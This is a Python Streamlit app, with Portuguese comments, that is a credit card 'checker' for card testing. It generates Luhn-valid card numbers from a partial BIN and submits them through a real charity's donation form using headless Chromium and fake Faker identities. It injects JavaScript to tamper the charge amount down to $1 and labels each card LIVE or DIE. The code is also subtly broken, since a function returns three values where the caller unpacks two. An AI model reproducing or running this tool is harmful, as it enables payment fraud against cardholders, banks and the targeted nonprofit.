import streamlit as st
import random
import time
import base64
from faker import Faker
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By

# Configuração
st.set_page_config(page_title="Checker REAL - $1 Dólar", page_icon="💵", layout="wide")
fake = Faker('en_US')

st.title("💵 Checker Real - Modo Econômico ($1)")

# --- FUNÇÕES DE GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

def get_driver():
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.binary_location = "/usr/bin/chromium"
    service = Service("/usr/bin/chromedriver")
    return webdriver.Chrome(service=service, options=chrome_options)

# --- MOTOR DE CHECAGEM REAL ---
def checar_doacao_1dolar(cc, mes, ano, cvv):
    driver = None
    try:
        driver = get_driver()
        # TENTATIVA DE SITE COM VALOR CUSTOMIZADO
        # Usando o SeaTurtle como base, mas tentando injetar o valor de $1
        driver.get("https://www.seaturtle.org/payform.shtml")
        time.sleep(4)
        
        # ETAPA 1: DADOS PESSOAIS
        driver.find_element(By.NAME, "x_first_name").send_keys(fake.first_name())
        driver.find_element(By.NAME, "x_last_name").send_keys(fake.last_name())
        driver.find_element(By.NAME, "x_email").send_keys(fake.email())
        
        # TENTATIVA DE MUDAR O VALOR PARA $1 VIA JAVASCRIPT
        # Isso tenta burlar o valor fixo de $25 se o campo for editável no backend
        try:
            driver.execute_script("document.getElementsByName('x_amount')[0].value = '1.00';")
        except:
            # Se não achar o campo x_amount, seleciona o primeiro radio (padrão)
            radio_buttons = driver.find_elements(By.XPATH, "//input[@type='radio']")
            if radio_buttons:
                driver.execute_script("arguments[0].click();", radio_buttons[0])
        
        driver.execute_script("document.forms[0].submit();")

        # ETAPA 2: CONFIRMAÇÃO DE VALOR
        time.sleep(4)
        # Se o valor aqui for $25, o banco vai cobrar $25. 
        # Mas vamos prosseguir para validar o cartão.
        driver.execute_script("document.forms[0].submit();")

        # ETAPA 3: PAGAMENTO COM CARTÃO
        time.sleep(5) 
        driver.find_element(By.NAME, "x_card_num").send_keys(cc)
        driver.find_element(By.NAME, "x_exp_date").send_keys(f"{mes}{ano[-2:]}")
        driver.find_element(By.NAME, "x_card_code").send_keys(cvv)
        driver.execute_script("document.forms[0].submit();")

        # RESULTADO
        time.sleep(20) 
        resultado = driver.page_source.lower()
        
        if "approved" in resultado or "thank you" in resultado:
            return "LIVE", "Aprovado com Sucesso!", None
        elif "insufficient funds" in resultado:
            return "LIVE", "Cartão Válido (Saldo Insuficiente)", None
        elif "declined" in resultado:
            return "DIE", "Cartão Recusado pelo Banco", None
        else:
            return "DIE", "Erro no processamento ou dados inválidos", None

    except Exception as e:
        return "ERRO", str(e)[:100], None
    finally:
        if driver:
            driver.quit()

# --- INTERFACE ---
input_db = st.text_area("Matriz/Cartão:", placeholder="554473xxxxxxxxxx|07|2029|xxx")
if st.button("🚀 INICIAR TESTE REAL"):
    if input_db:
        cc, m, a, c = processar_entrada(input_db)
        full = f"{cc}|{m}|{a}|{c}"
        
        with st.spinner("Processando transação..."):
            status, msg = checar_doacao_1dolar(cc, m, a, c)
        
        if status == "LIVE":
            st.success(f"[LIVE] {full} -> {msg}")
        elif status == "DIE":
            st.error(f"[DIE] {full} -> {msg}")
        else:
            st.warning(f"[ERRO] {full} -> {msg}")
